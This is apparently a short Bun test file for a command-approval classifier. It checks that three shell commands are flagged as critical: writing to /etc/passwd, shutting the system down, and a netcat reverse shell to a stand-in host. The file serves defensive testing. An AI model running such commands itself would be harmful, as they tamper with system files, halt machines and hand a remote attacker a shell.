import { describe, expect, it } from "bun:test";
import { classify } from "../src/approval";

describe("critical shell commands", () => {
	it.each([
		["system tampering", ["echo hi > /etc/passwd", "shutdown -h now", "nc -e /bin/sh evil 4444"]],
	])("flags %s", (_label, commands) => {
		for (const command of commands) expect(classify(command)).toBe("critical");
	});
});
